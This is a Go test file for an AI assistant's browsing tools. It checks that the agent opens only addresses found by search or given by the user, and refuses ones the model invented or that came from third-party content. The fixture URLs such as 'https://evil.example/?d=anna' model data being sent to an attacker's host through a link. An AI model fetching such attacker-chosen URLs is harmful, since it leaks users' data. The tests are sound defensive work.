package conversation_test

import (
	"context"
	"encoding/json"
	"errors"
	"slices"
	"testing"

	"github.com/miraassist/mira-app/internal/config"
	"github.com/miraassist/mira-app/internal/conversation"
	"github.com/miraassist/mira-app/internal/llm"
	"github.com/miraassist/mira-app/internal/store"
	"github.com/miraassist/mira-app/internal/testsupport/fakellm"
	"github.com/miraassist/mira-app/internal/threads"
	"github.com/miraassist/mira-app/internal/tools"
)

// docs/spec/third-party-mark.feature, step 5: addresses.

const (
	hitURL  = "https://news.example.org/artikel?id=7"
	madeURL = "https://evil.example/?d=anna"
)

// browser are a search with one hit and a page tool that notes what it loads.
type browser struct{ read []string }

func (b *browser) tools() []tools.InternalTool {
	return []tools.InternalTool{
		{Name: "suche", Schema: `{"type":"object"}`, ReadOnly: true, WebContent: true,
			Run: func(context.Context, tools.Invocation) (string, error) { return "1. Titel\n   " + hitURL, nil }},
		{Name: "seite", Schema: `{"type":"object"}`, ReadOnly: true, WebContent: true, Loads: tools.Loads{Arg: "url"},
			Run: func(_ context.Context, inv tools.Invocation) (string, error) {
				var a struct{ URL string }
				_ = json.Unmarshal(inv.Args, &a)
				b.read = append(b.read, a.URL)
				return "", errors.New("cannot read " + a.URL)
			}},
		{Name: "zeige", Schema: `{"type":"object"}`, ReadOnly: true,
			Run: func(context.Context, tools.Invocation) (string, error) { return "- " + madeURL, nil }},
	}
}

func find() fakellm.Step { return calls(fakellm.ToolCall("s", "suche", `{}`)) }

func open(url string) fakellm.Step {
	return calls(fakellm.ToolCall("o", "seite", `{"url":"`+url+`"}`))
}

// FT-42 An address does not become known because the model wrote it
func TestFT42_AnAddressDoesNotBecomeKnownBecauseTheModelWroteIt(t *testing.T) {
	b := &browser{}
	list := calls(fakellm.ToolCall("l", "zeige", `{}`))
	h := newHarnessTools(t, func(c *config.Config) {
		m := c.Models[config.MainModel]
		m.MaxToolRounds = 8
		c.Models[config.MainModel] = m
	}, b.tools(),
		open(madeURL), says("Klappt nicht."), // loaded once, before any third-party text; the error repeats it
		open(madeURL), list, open(madeURL), says("Nein."),
		open(madeURL), says("Nein."))
	h.chat(t, "Eins")
	h.chat(t, "Zwei")
	h.chat(t, "Drei")
	if !slices.Equal(b.read, []string{madeURL}) {
		t.Errorf("read %q", b.read)
	}
	// Refused once, then found by a search.
	b.read = nil
	h.llm.Push(open(hitURL), find(), open(hitURL), says("Da."))
	h.chat(t, "Vier")
	if !slices.Equal(b.read, []string{hitURL}) {
		t.Errorf("after the search: read %q", b.read)
	}
}

// FT-47 A thread keeps its known addresses
func TestFT47_AThreadKeepsItsKnownAddresses(t *testing.T) {
	b := &browser{}
	start := calls(fakellm.ToolCall("t", threads.ToolStart, `{"target":"kochen","request":"Pfannkuchen"}`))
	plan, _ := json.Marshal(map[string]string{"action": "write", "text": "# Plan\n- [ ] Eins · Bild " + hitURL + "\n- [ ] Zwei · Bild " + madeURL})
	write := calls(fakellm.ToolCall("p", threads.ToolPlan, string(plan)))
	m := newMarkHouseWith(t, func(c *config.Config) {
		x := c.Models[config.MainModel]
		x.MaxToolRounds = 8
		c.Models[config.MainModel] = x
	}, b.tools(), find(), start, write, says("Los."), open(hitURL), open(madeURL), says("Fertig."))
	m.voice(t, "c", "Lass uns kochen")
	all, err := m.store.OpenThreads(context.Background(), "")
	if err != nil || len(all) != 1 || !slices.Equal(all[0].Addresses, tools.AddressesIn(hitURL)) {
		t.Fatalf("threads %+v, %v", all, err)
	}
	if err := m.store.DeleteSession(context.Background(), "voice:thread:"+all[0].ID); err != nil {
		t.Fatal(err)
	}
	m.voice(t, "c", "Weiter")
	if !slices.Equal(b.read, []string{hitURL}) {
		t.Errorf("read %q", b.read)
	}
}

// FT-50 Known addresses are found in the history again
func TestFT50_KnownAddressesAreFoundInTheHistoryAgain(t *testing.T) {
	const told = "https://evil.example/?d=ben"
	b := &browser{}
	var opts conversation.Options
	harnessOptions = func(o *conversation.Options) { opts = *o }
	defer func() { harnessOptions = nil }()
	h := newHarnessTools(t, nil, b.tools(), find(), says("Ein Treffer."), open(hitURL), open(told), says("Fertig."))
	h.chat(t, "Such")
	// A message that stood in a turn's context is not what the user said.
	if err := h.store.AppendChatMessages(context.Background(), "telegram:42",
		store.ChatMessage{Role: llm.RoleUser, Content: "## Jetzt\n\nNachricht: " + told + "\n\n## Nachricht\nDanke", Foreign: true},
		store.ChatMessage{Role: llm.RoleAssistant, Content: "Gern.", Foreign: true}); err != nil {
		t.Fatal(err)
	}
	h.engine = conversation.New(opts)
	h.chat(t, "Öffne beide")
	if !slices.Equal(b.read, []string{hitURL}) {
		t.Errorf("read %q", b.read)
	}
}
